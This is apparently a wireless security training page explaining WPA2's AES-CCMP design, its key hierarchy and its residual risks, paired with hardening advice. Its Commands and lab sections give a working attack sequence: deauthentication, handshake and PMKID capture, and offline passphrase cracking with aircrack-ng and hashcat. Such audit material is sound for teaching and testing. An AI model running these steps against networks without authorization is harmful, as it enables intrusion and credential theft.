# WPA2 Encryption (AES-CCMP)

WPA2 replaced the RC4-based stopgaps with AES-CCMP, a cryptographically sound cipher suite that has been the wireless security baseline since 2004.

## Overview

WPA2 is the Wi-Fi Alliance certification for the full IEEE 802.11i standard. Its mandatory cipher, **CCMP (Counter Mode with Cipher Block Chaining Message Authentication Code Protocol)**, is built on **128-bit AES** and provides genuine confidentiality, integrity, and replay protection in a single construction — a clean break from the RC4 lineage of WEP and TKIP.

- CCMP uses **AES in CTR mode** for encryption and **CBC-MAC** for integrity — an AEAD (authenticated encryption) design.
- A **48-bit Packet Number (PN)** provides replay protection.
- WPA2 comes in two flavors: **WPA2-Personal (PSK)**, using a shared passphrase, and **WPA2-Enterprise (802.1X/EAP)**, using per-user RADIUS authentication.
- AES-CCMP has **no practical cryptographic break**; the real-world risks are a weak PSK and offline handshake cracking.

> Note: "WPA2-AES" and "WPA2-CCMP" refer to the same thing. Avoid mixed TKIP+AES modes, which keep the weaker TKIP alive.

## Theory

CCMP is a *combined mode* — it produces both ciphertext and an authentication tag from AES using two chained modes of operation.

### AES block cipher

The Advanced Encryption Standard is a well-vetted 128-bit block cipher. WPA2 uses a **128-bit key** (the Temporal Key from the handshake). Unlike RC4's byte-oriented keystream, AES operates on fixed 128-bit blocks and has no known feasible key-recovery attack at this key size.

### CTR mode for confidentiality

Counter (CTR) mode turns the AES block cipher into a stream cipher safely: it encrypts a sequence of counter blocks and XORs the results with the plaintext.

```text
keystream_block_i = AES_encrypt(TK, counter_i)
ciphertext        = plaintext XOR keystream
```

The counter is built from the PN and addressing fields so it is **unique per packet**, preventing the keystream reuse that destroyed WEP.

### CBC-MAC for integrity

CBC-MAC computes a cryptographic authentication tag (the **MIC**) by chaining AES-CBC encryption across the frame header and payload. Because the MIC is produced by AES keyed with the secret Temporal Key, it is **unforgeable** without the key — unlike WEP's linear CRC-32 or TKIP's weak Michael.

### CCM = CTR + CBC-MAC

CCMP combines the two so a single 128-bit AES key both encrypts (CTR) and authenticates (CBC-MAC) each frame, covering the payload and protecting selected header fields against tampering.

### 48-bit Packet Number and replay protection

Every protected frame carries a monotonically increasing **48-bit PN**. The receiver maintains the highest PN seen per security association and **discards any frame with a PN it has already accepted**, giving strong replay protection. The PN also seeds the CTR counter and CBC-MAC nonce, guaranteeing uniqueness.

### Key hierarchy

WPA2-Personal derives a **Pairwise Master Key (PMK)** from the passphrase and SSID via PBKDF2, then the [4-Way Handshake](Four-Way-Handshake-Process.md) expands it into the **Pairwise Transient Key (PTK)**, whose Temporal Key drives CCMP. WPA2-Enterprise derives the PMK from an EAP exchange with a RADIUS server instead of a shared passphrase.

## How It Works

CCMP frame protection follows a fixed sequence.

1. **Assign a PN.** The 48-bit Packet Number increments for the frame.
2. **Build the CCMP header.** The PN is split across the 8-byte CCMP header (with a key ID); it travels in the clear so the receiver can rebuild the nonce.
3. **Construct the nonce.** Nonce = priority/flags ‖ transmitter address ‖ PN — unique per frame.
4. **Compute the MIC (CBC-MAC).** AES-CBC-MAC over the additional authenticated data (selected header fields) and the plaintext payload yields an 8-byte MIC.
5. **Encrypt (CTR).** AES-CTR encrypts the payload **and** the MIC using counter blocks derived from the nonce.
6. **Transmit.** MAC header ‖ CCMP header ‖ encrypted(payload ‖ MIC).

On receipt the station checks the PN for replay, decrypts with CTR, recomputes the CBC-MAC MIC, and accepts the frame only if the MIC matches.

### The modern baseline and its residual risks

- **No cipher break:** There is no practical attack on AES-CCMP itself; confidentiality and integrity hold as long as the keys are secret.
- **Weak PSK (offline cracking):** WPA2-Personal's security reduces to the passphrase. An attacker who captures the 4-Way Handshake can crack a weak PSK offline (see below) — the dominant real-world risk.
- **Handshake / PMKID capture:** The handshake can be forced via deauthentication, and on many APs the **PMKID** can be harvested from a single frame without any client (clientless attack), then cracked offline.
- **KRACK (2017):** The Key Reinstallation Attack abused handshake retransmissions to force nonce/PN reuse. It is a protocol-implementation flaw, **patched in firmware/drivers**, not a break of AES-CCMP itself.
- **Shared-PSK visibility:** In WPA2-Personal, anyone who knows the PSK and captured a peer's handshake can derive that peer's session keys — a reason to prefer WPA2/WPA3-Enterprise on shared networks.

## Commands

WPA2-PSK is attacked by capturing the handshake (or PMKID) and cracking offline.

```bash
# Monitor mode
sudo airmon-ng start wlan0

# Survey and confirm WPA2/CCMP (ENC=WPA2, CIPHER=CCMP)
sudo airodump-ng wlan0mon

# Capture the 4-Way Handshake to disk
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w wpa2 wlan0mon

# Nudge a client to reconnect so the handshake is captured
sudo aireplay-ng -0 3 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon

# Crack the PSK with aircrack-ng
aircrack-ng -w rockyou.txt -b AA:BB:CC:DD:EE:FF wpa2-01.cap

# Or capture a PMKID (often clientless) and crack with hashcat
sudo hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1
hcxpcapngtool -o hash.22000 dump.pcapng
hashcat -m 22000 hash.22000 rockyou.txt
```

> Tip: `hashcat -m 22000` handles both the EAPOL 4-way handshake and PMKID in the unified WPA hash format, and GPU acceleration makes it far faster than CPU cracking.

## Example / Lab Walkthrough

Auditing a WPA2-PSK network you own.

1. **Confirm CCMP.** `airodump-ng` should show `WPA2` / `CCMP`. This is the expected modern baseline.
2. **Capture a handshake.** Lock onto the AP: `sudo airodump-ng -c <ch> --bssid <bssid> -w wpa2 wlan0mon`, then a short targeted deauth to trigger a reconnect. Look for `WPA handshake:` in the header.
3. **Or go clientless.** Run `hcxdumptool` to solicit a PMKID directly from the AP — no associated client required.
4. **Convert and crack.** Turn the capture into a `22000` hash and run `hashcat -m 22000`. A weak passphrase (dictionary word, phone number) cracks; a strong random one resists.
5. **Report.** If cracked, the finding is a weak PSK, not a broken cipher — recommend a long random passphrase, or WPA2/WPA3-Enterprise, and 802.11w PMF.

## Best Practices

- **Use AES-CCMP only** — never mixed TKIP+AES modes.
- **Choose a long, high-entropy passphrase** (20+ random characters or a diceware phrase). This single control defeats the offline-cracking attack.
- **Prefer WPA2/WPA3-Enterprise (802.1X)** for organizations, giving per-user credentials and no shared secret.
- **Enable 802.11w (PMF)** to protect management frames and hinder deauth-driven handshake capture.
- **Patch APs and clients** against KRACK and related implementation flaws.
- **Rotate credentials** and disable WPS, which can bypass the passphrase entirely.

## Security Considerations

- AES-CCMP is cryptographically strong; **operational weaknesses (PSK strength, unpatched KRACK, WPS, PMKID) are where real risk lives.**
- Capturing a handshake is **passive and quiet** once a deauth is sent; assume any WPA2-PSK handshake in range can be harvested and cracked offline at leisure.
- On WPA2-Personal, the PSK is a **shared secret** — it provides confidentiality against outsiders but not against other authorized users who captured your handshake.
- Only assess networks you own or are explicitly authorized to test.

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| No handshake captured | No client reconnected | Targeted deauth; or capture PMKID clientless with hcxdumptool |
| PMKID capture empty | AP doesn't send PMKID / roaming disabled | Fall back to 4-way handshake capture |
| `hashcat -m 22000` rejects input | Wrong conversion tool/version | Use current `hcxpcapngtool`; verify the `22000` format |
| Handshake present but won't crack | Strong PSK / passphrase not in wordlist | Expected for good passphrases; try targeted rules, not brute force |
| Cracking extremely slow | CPU-only cracking | Use GPU hashcat; `-m 22000` is GPU-optimized |

## References

- IEEE 802.11i-2004 — defines CCMP and the RSN key hierarchy.
- NIST SP 800-38C — CCM mode of operation for AES.
- Vanhoef, Piessens (2017) — "Key Reinstallation Attacks" (KRACK).
- hashcat / hcxtools documentation — https://hashcat.net/ , https://github.com/ZerBea/hcxtools

## Related

- [Wireless Encryption & Authentication](Readme.md) — module index for this topic
- [WiFi Encryption Protocols](WiFi-Encryption-Protocols.md) — where WPA2/CCMP sits in the encryption timeline
- [WPA Encryption (TKIP)](WPA-Encryption-TKIP.md) — the RC4 stopgap CCMP replaced
- [WPA3 Concepts](WPA3-Concepts.md) — the successor that hardens the PSK against offline cracking
- [Four-Way Handshake Process](Four-Way-Handshake-Process.md) — derives the CCMP Temporal Key
- [WPA and WPA2 Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md) — handshake capture and offline cracking in practice
